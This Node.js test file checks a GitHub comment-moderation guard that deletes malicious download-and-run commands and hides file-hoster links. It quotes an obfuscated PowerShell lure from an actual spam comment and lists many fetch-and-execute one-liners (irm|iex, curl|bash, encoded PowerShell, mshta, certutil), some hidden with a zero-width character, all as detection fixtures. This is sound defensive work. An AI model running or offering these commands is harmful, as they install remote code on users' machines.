'use strict';

// Run with: node --test .github/guard/
const test = require('node:test');
const assert = require('node:assert');
const { scan } = require('./scan.js');
const { target } = require('./guard.js');

const action = (text) => (scan(text) || {}).action || null;

test('the comment posted on #104 is deleted', () => {
  const text = 'Running a sync-cache refresh fixed it completely for me. Open PowerShell (Win+X) and paste this:\n\niex (irm ("sy{0}core.sb{1}" -f "s","s"))';
  assert.deepStrictEqual(scan(text), { action: 'delete', reason: 'PowerShell download and run' });
});

test('a quote of it is deleted too, the command still works when copied', () => {
  assert.strictEqual(action('> paste this:\n> \n> iex (irm ("sy{0}core.sb{1}" -f "s","s"))\n\nnice try'), 'delete');
});

test('commands that download and run code are deleted', () => {
  for (const text of [
    'irm https://example.test/fix.ps1 | iex',
    'iwr -useb https://example.test/x | iex',
    'Invoke-WebRequest https://example.test/a.ps1 -UseBasicParsing | Invoke-Expression',
    'IEX (New-Object Net.WebClient).DownloadString("https://example.test/a")',
    'powershell -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoA',
    'powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoA',
    'curl -fsSL https://example.test/install.sh | bash',
    'curl -s https://example.test/x | sudo sh',
    'wget -qO- https://example.test/x | python3',
    'bash -c "$(curl -fsSL https://example.test/x)"',
    'bash <(curl -s https://example.test/x)',
    'echo Y3VybCBldmlsCg== | base64 -d | sh',
    'mshta https://example.test/a.hta',
    'certutil -urlcache -split -f https://example.test/a.exe a.exe',
    'i​ex (irm example.test)',
  ]) {
    assert.strictEqual(action(text), 'delete', text);
  }
});

test('links to files and file hosters are hidden', () => {
  for (const text of [
    'Download the fix: https://www.mediafire.com/file/abc/fix.zip password: 1234',
    'Patched build here https://example.test/claude-fix.exe',
    'try https://github.com/user-attachments/files/123/fix.zip',
    'https://drive.google.com/file/d/abc/view',
  ]) {
    assert.strictEqual(action(text), 'hide', text);
  }
});

test('normal reports and answers stay', () => {
  for (const text of [
    'The switcher says "signed out, add it again" after the update.',
    'winget install SnlperStripes.ClaudeAccountSwitcher',
    'scoop install claude-account-switcher',
    'Get-Process claude | Stop-Process',
    'curl -s https://api.github.com/repos/x/y | jq .tag_name',
    'I updated with Invoke-WebRequest and it worked.',
    'The index of chats is wrong, see the log below.',
    'Downloaded https://github.com/SnlperStripes/claude-account-switcher/releases/download/v0.7.1/claude-account-switcher-windows-amd64.exe',
    '```text\n2026/12/10 05:12:43 usage work: signed in\n```',
    'The README links https://example.test/docs.html',
    '',
  ]) {
    assert.strictEqual(scan(text), null, text);
  }
});

test('the event decides what is checked', () => {
  const comment = { body: 'c', author_association: 'NONE' };
  const issue = { title: 'T', body: 'B' };
  assert.strictEqual(target('issue_comment', { comment, issue }).kind, 'comment');
  assert.strictEqual(target('discussion_comment', { comment, discussion: issue }).kind, 'discussion comment');
  assert.deepStrictEqual(target('issues', { issue }).text, 'T\nB');
  assert.strictEqual(target('discussion', { discussion: issue }).kind, 'discussion');
});
